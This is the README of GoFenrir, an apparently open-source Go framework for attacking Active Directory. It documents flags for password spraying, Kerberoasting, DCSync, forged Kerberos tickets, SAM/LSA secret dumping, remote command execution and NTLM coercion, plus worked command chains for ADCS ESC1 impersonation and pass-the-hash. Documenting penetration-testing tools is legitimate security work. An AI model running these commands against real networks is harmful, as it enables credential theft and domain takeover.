<p align="center">
  <img src="assets/logo.png" alt="GoFenrir Logo" width="200"/>
</p>

<h1 align="center">GoFenrir</h1>

<p align="center">
  Active Directory enumeration and attack framework written in Go, built on top of <a href="https://github.com/TheManticoreProject/Manticore">TheManticoreProject/Manticore</a>.
</p>

## What is GoFenrir?

GoFenrir is an Active Directory offensive framework inspired by [NetExec](https://github.com/Pennyw0rth/NetExec). Where NetExec relies on Impacket, GoFenrir uses [Manticore](https://github.com/TheManticoreProject/Manticore) as its protocol backend. Everything is written in Go - single binary, no Python, no dependency hell.

## Supported Protocols

| Protocol | Status | Notes |
|----------|--------|-------|
| LDAP / LDAPS | Working | Full enumeration + attack support |
| SMB v1/v2/v3 | Working | Auto-negotiated (SMB1 legacy targets, SMB2/3 modern Windows) |
| Kerberos | Working | Native (no external library): auth (`-k`/PTT), Kerberoast, ASREPRoast, DCSync, Shadow Credentials |

Protocol support grows alongside [TheManticoreProject/Manticore](https://github.com/TheManticoreProject/Manticore).

## Usage

```
Usage:
  gf [protocol] [flags]

Available Protocols:
  ldap       Interact with LDAP/LDAPS
  smb        Interact with SMB (v1/v2/v3)

Global Flags:
  -t, --target string     Target IP or hostname
  -u, --username string   Username
  -p, --password string   Password
  -H, --hash string       NT hash (format: [LM:]NT)
  -d, --domain string     Domain

Options:
      --threads int       Number of concurrent threads (default 1)
      --timeout int       Timeout per thread in seconds (default 30)
      --log string        Export output to a file
      --verbose           Verbose output
      --debug             Debug output
  -h, --help              Show this help
```

### LDAP

```
Usage:
  gf ldap [target...] [flags]

Interact with LDAP/LDAPS


Connection:
  -d, --domain string                  Domain
  -H, --hash string                    NT hash (format: [LM:]NT)
      --from-db                        Reuse a stored secret from the loot DB for -u when no -p/-H is given (prefers a hash)
      --targets-from-db                Add every host already in the loot DB to the target list
      --no-banner                      Skip the host banner (name, domain, signing, channel binding) shown on login
      --no-bruteforce                  Pair -u and -p files line by line (user[i]:pass[i]) instead of trying every combination
      --oneline                        Render the host banner on a single compact line instead of a tree
  -p, --password string                Password or file of passwords
      --port int                       LDAP port
  -t, --target string                  Target IP, hostname, CIDR, or file path
      --tls                            Use LDAPS (TLS, port 636)
  -u, --username string                Username or file of usernames

Authentication:
      --aes-key string                 Kerberos AES128/AES256 key (hex) for authentication (implies -k)
      --ccache string                  Path to a Kerberos ccache (FILE) for pass-the-ticket (implies -k; default: $KRB5CCNAME)
      --cert string                    PEM certificate for PKINIT (certificate auth, e.g. from an ADCS/ESC attack); implies -k
  -k, --kerberos                       Authenticate with Kerberos (GSSAPI); derives a TGT from password/hash/AES key or uses a ccache/kirbi
      --key string                     PEM private key matching --cert
      --keytab string                  Path to a Kerberos keytab for authentication (implies -k)
      --kirbi string                   Path to a .kirbi (KRB-CRED) for pass-the-ticket (implies -k)

Enumeration:
      --admins                         Enumerate domain admins
      --computers                      Enumerate computer accounts with OS info
      --dcs                            Enumerate domain controllers
      --export-users string            Enumerate users and append their SAMAccountName to this file, one per line (implies --users)
      --gpos                           Enumerate Group Policy Objects
      --groups                         Enumerate groups
      --ous                            Enumerate Organizational Units
      --pwd-policy                     Get password policy
      --spray-users string             Enumerate domain users (needs a valid bind) then password-spray them over LDAP with this password/wordlist
      --trusts                         Enumerate domain trusts
      --users                          Enumerate users

Domain:
      --admin-count                    Find objects with adminCount=1 (AdminSDHolder protected)
      --domain-info                    Get domain info (functional level, SID, PDC, DNS servers, naming contexts)
      --maq                            Get ms-DS-MachineAccountQuota (machine accounts a user can create - RBCD/noPac)
      --privileged-groups              Enumerate privileged groups and their members (Domain Admins, Enterprise Admins, etc.)
      --pso                            Enumerate Fine-Grained Password Policies (PSO) and their targets

Kerberos:
      --asreproast                     Find AS-REP roastable accounts (pre-auth disabled)
      --continue-on-success            During --password-spray, keep testing a user's remaining passwords after a valid one is found (default: stop per user/host)
      --kerberoastable                 Find kerberoastable accounts (SPN-based)
      --lockout-threshold int          Domain lockout threshold: during --password-spray, stop at threshold-1 attempts per user/host to avoid locking accounts (0 = disabled)
      --password-spray                 Test credentials only (no enumeration) - use with -u file and -p password
      --roast-out string               Append --kerberoastable and --asreproast hashes to this file (hashcat format)

Delegation:
      --constrained                    Find accounts with constrained delegation + SPNs
      --impersonate string             User to impersonate for --s4u and forged tickets
      --rbcd                           Find accounts with resource-based constrained delegation configured
      --s4u string                     Constrained-delegation abuse: S4U2Self+S4U2Proxy to this target SPN as --impersonate, export ccache/kirbi (uses -u creds/-H/--aes-key)
      --unconstrained                  Find accounts with unconstrained delegation (excludes DCs)

Ticket Forging:
      --diamond                        Forge a diamond ticket: get a real TGT (-u/-p or -H) then re-stamp its PAC with --forge-key (krbtgt key), adding Domain/Enterprise Admins
      --forge-key string               Signing key (hex): krbtgt key for --golden, service account key for --silver (NT hash = RC4, or AES128/256)
      --forge-key-etype int            Encryption type of --forge-key (0=auto: 16B->RC4, 32B->AES256; use 17 for AES128)
      --forge-rid uint32               RID of the impersonated account in forged tickets
      --forge-sid string               Domain SID for forged tickets (auto-resolved from the domain when omitted)
      --golden                         Forge a golden ticket (needs --forge-key = krbtgt key); exports ccache/kirbi
      --out string                     Base filename for exported tickets (default: the impersonated account name)
      --sapphire                       Forge a sapphire ticket: graft --impersonate's real PAC (S4U2Self+U2U) into a TGT signed with --forge-key (krbtgt key)
      --silver string                  Forge a silver ticket for this SPN (needs --forge-key = service account key); exports ccache/kirbi

ADCS:
      --adcs                           Enumerate CAs and templates, detect ESC1/ESC2/ESC3/ESC4/ESC9

Credential Attacks:
      --dcsync string                  DCSync secrets via MS-DRSR: "all" (default), "DOMAIN\user", "user@domain", a DN, or a bare username (requires replication rights)
      --find-aces                      Find dangerous ACEs (GenericAll, WriteDACL, ForceChangePassword, DCSync...) on domain, groups, adminCount users, computers
      --gmsa                           Dump gMSA passwords as NT hashes (requires read access to msDS-ManagedPassword)
      --laps                           Dump LAPS passwords (LAPSv1: ms-Mcs-AdmPwd, LAPSv2: msLAPS-Password)
      --shadow-creds                   Find objects with shadow credentials (msDS-KeyCredentialLink)
      --shadow-creds-add string        Shadow Credentials attack on a target sAMAccountName: write msDS-KeyCredentialLink, PKINIT, UnPAC-the-hash, then clean up (requires GenericWrite over the target)
      --weak-accounts                  Find accounts with dangerous UAC flags (no pwd required, reversible encryption, DES...)

Other:
  -L, --list-modules                   List available modules and exit
  -M, --module stringSlice             Run module(s) by name (comma-separated); see -L

Global:
      --threads int             Number of concurrent threads (default 1)
      --timeout int             Timeout per thread in seconds (default 30)
      --log string              Export output to a file
      --timestamp               Prefix each line with a timestamp (off by default)
      --jsonl                   Emit --password-spray results as JSON lines
      --only-success            Spray: hide failed attempts
      --out-valid string        Spray: append valid creds (user:secret) to a file
      --verbose                 Verbose output
      --debug                   Debug output
  -h, --help                    Show this help
```

### SMB

```
Usage:
  gf smb [target...] [flags]

Interact with SMB (v1/v2/v3)


Connection:
      --connect-timeout int            Per-attempt connect/negotiate timeout in seconds (0 = manticore default, <0 = no limit)
  -d, --domain string                  Domain
  -H, --hash string                    NT hash (format: [LM:]NT)
      --from-db                        Reuse a stored secret from the loot DB for -u when no -p/-H is given (prefers a hash)
      --targets-from-db                Add every host already in the loot DB to the target list
      --local-auth                     Authenticate against the target's local SAM instead of the domain (ignores --domain)
      --no-banner                      Skip the host banner (OS, dialect, SMBv1, signing, null session) shown on login
      --no-bruteforce                  Pair -u and -p files line by line (user[i]:pass[i]) instead of trying every combination
      --oneline                        Render the host banner on a single compact line instead of a tree
  -p, --password string                Password or file of passwords
      --port int                       SMB port
  -t, --target string                  Target IP, hostname, CIDR, or file path
  -u, --username string                Username or file of usernames

Authentication:
      --aes-key string                 Kerberos AES128/AES256 key (hex) for authentication (implies -k)
      --ccache string                  Path to a Kerberos ccache for pass-the-ticket (implies -k; default: $KRB5CCNAME)
  -k, --kerberos                       Authenticate with Kerberos (SPNEGO); uses a ccache/kirbi/keytab/AES key, or derives a TGT from password/hash
      --keytab string                  Path to a Kerberos keytab for authentication (implies -k)
      --kirbi string                   Path to a .kirbi (KRB-CRED) for pass-the-ticket (implies -k)

Enumeration:
      --check-autologon                Read AutoLogon credentials from HKLM\...\Winlogon via MS-RRP (winreg)
      --coerce-method string           Coercion method: petitpotam (MS-EFSR), printerbug (MS-RPRN), shadowcoerce (MS-FSRVP) or dfscoerce (MS-DFSNM)
      --coerce-to string               Trigger coercion: target authenticates to <attacker_ip> (capture with Responder)
      --continue-on-success            During --password-spray, keep testing a user's remaining passwords after a valid one is found (default: stop per user/host)
      --depth int                      Maximum spider recursion depth (0 = unlimited)
      --enum-av                        Detect installed AV/EDR by matching enumerated services against known signatures
      --enum-rpc                       Enumerate registered RPC endpoints via the endpoint mapper (EPM, port 135 via IPC$)
      --exec string                    Execute a command on the target (see --exec-method)
      --exec-method string             Execution method: smbexec (MS-SCMR service) or atexec (MS-TSCH scheduled task)
      --gpp-passwords                  Search SYSVOL for GPP cpasswords and decrypt them (MS14-025)
      --local-groups                   Enumerate local groups and their members via SAMR+LSA
      --lockout-threshold int          Domain lockout threshold: during --password-spray, stop at threshold-1 attempts per user/host to avoid locking accounts (0 = disabled)
      --loggedon-users                 Enumerate logged-on users via MS-WKST (NetrWkstaUserEnum)
      --lsa                            Dump LSA secrets ($MACHINE.ACC, service accounts, DPAPI) via remote registry (requires local admin)
      --lsa-settings                   Read LSA security settings: WDigest, RunAsPPL, LmCompatibilityLevel, null session restrictions
      --no-output                      Suppress command output (use with --exec for fire-and-forget)
      --null-session                   Check for null/anonymous session
      --password-spray                 Test credentials only (no enumeration) - use with -u file and -p password
      --rid-brute                      Enumerate users/groups via SAMR (RID cycling fallback if enumeration denied)
      --rid-end uint32                 Ending RID for cycling fallback
      --rid-start uint32               Starting RID for cycling fallback
      --server-info                    Query server name, OS version and roles via srvsvc NetrServerGetInfo
      --services                       Enumerate services via MS-SCMR (svcctl) including binary path and run-as account
      --services-filter string         Filter services by state: "running" or "stopped" (default: all)
      --sam                            Dump local SAM NT hashes via remote registry (requires local admin)
      --secrets                        Dump both SAM and LSA secrets (= --sam --lsa)
      --sessions                       Enumerate active SMB sessions via srvsvc (useful on DCs to spot admin sessions)
      --shares                         Enumerate all shares via NetrShareEnum with access check (falls back to probing common names if denied)
      --spider string                  Recursively list files on a share (e.g. SYSVOL) or "all" for every readable share
      --spider-filter string           Glob pattern to match filenames (e.g. "*.xml", "pass*", default: all files)
      --who-has-priv string            List accounts holding a privilege (e.g. SeDebugPrivilege) or "all" for every non-empty privilege
      --zerologon                      Check for Zerologon (CVE-2020-1472) - detection only, does not reset the machine password

ADCS:
      --alt-upn string                 ESC1: UPN to impersonate in the cert SAN (e.g. administrator@domain)
      --ca string                      CA name for --req-cert (e.g. north-WINTERFELL-CA, from the --adcs output)
      --req-cert                       Request a certificate from an AD CS CA via MS-ICPR (ESC1 with --alt-upn); writes cert/key for PKINIT
      --template string                Certificate template for --req-cert

Other:
  -L, --list-modules                   List available modules and exit
  -M, --module stringSlice             Run module(s) by name (comma-separated); see -L

Global:
      --threads int             Number of concurrent threads (default 1)
      --timeout int             Timeout per thread in seconds (default 30)
      --log string              Export output to a file
      --timestamp               Prefix each line with a timestamp (off by default)
      --jsonl                   Emit --password-spray results as JSON lines
      --only-success            Spray: hide failed attempts
      --out-valid string        Spray: append valid creds (user:secret) to a file
      --verbose                 Verbose output
      --debug                   Debug output
  -h, --help                    Show this help
```

## Installation

Via `go install` (installs both `gf` and the loot console `gfdb`):

```bash
go install github.com/0xbbuddha/GoFenrir/cmd/gf@latest
go install github.com/0xbbuddha/GoFenrir/cmd/gfdb@latest
```

From source:

```bash
git clone https://github.com/0xbbuddha/GoFenrir
cd GoFenrir
go build -o gf ./cmd/gf/
go build -o gfdb ./cmd/gfdb/
```

## Loot store (gfdb)

Every run records what it finds (hosts, valid credentials, local-admin
relations, shares) to a SQLite database at `~/.gofenrir/<workspace>/store.db`.
Pick a workspace with `--workspace <name>` (default: `default`), or disable the
store entirely with `--no-db`. Browse the accumulated loot with `gfdb`:

```bash
gfdb summary          # counts + store path
gfdb hosts            # IP, name, domain, OS, signing
gfdb creds            # domain, username, secret, type, ADMIN ON (hosts)
gfdb hashes           # NT hashes as user:nthash for hashcat -m 1000 --username
gfdb admins           # which credential is local admin on which host
gfdb shares           # shares discovered, with access
gfdb export           # dump the whole store as JSON (for other tooling)
gfdb workspaces       # list workspaces that have a store (current marked *)
gfdb hosts <filter>   # any table command takes an optional substring filter
gfdb -w <workspace> … # read a non-default workspace
```

Credentials captured in the store can be reused directly for authentication with
`--from-db` (nxc `-id` style): give `-u <user>` with no `-p`/`-H` and gf pulls that
user's stored secret (preferring a hash) and authenticates with it.

```
gf ldap <dc> -u eddard.stark -p ... --dcsync=all   # dump domain hashes into the store
gf smb  <dc> -u Administrator --from-db             # pass-the-hash with the stored NT hash
gf smb  -u Administrator --from-db --targets-from-db  # sweep every known host, reusing the stored hash
```

## AD CS / ESC1

Full chain against a vulnerable certificate template:

```bash
# 1. detect vulnerable templates (ESC1...) and the CA name
gf ldap 10.1.10.11 -u user -p pass --adcs

# 2. request a cert for the ESC1 template, impersonating a target (SAN UPN)
gf smb 10.1.10.11 -u user -p pass --req-cert --ca north-WINTERFELL-CA \
   --template ESC1 --alt-upn administrator@north.sevenkingdoms.local
#    -> writes administrator.crt / administrator.key

# 3. authenticate as the impersonated user with the cert (PKINIT)
gf ldap 10.1.10.11 -u administrator --cert administrator.crt --key administrator.key --users
```

## Built With

- [Go](https://golang.org/)
- [TheManticoreProject/Manticore](https://github.com/TheManticoreProject/Manticore)
- [Cobra](https://github.com/spf13/cobra)

## Disclaimer

For authorized security testing only.
